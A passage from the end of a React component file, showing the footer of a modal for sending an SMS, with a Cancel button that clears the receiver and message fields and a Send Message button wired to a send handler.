            <Button
              variant="flat"
              onPress={() => {
                onSendSMSModalClose();
                setSmsReceiver("");
                setSmsMessage("");
              }}
              className="bg-slate-800 text-slate-200 hover:bg-slate-700"
            >
              Cancel
            </Button>
            <Button
              color="primary"
              className="font-semibold"
              onPress={handleSendSMS}
            >
              Send Message
            </Button>
          </ModalFooter>
        </ModalContent>
      </Modal>
    </div>
  );
}
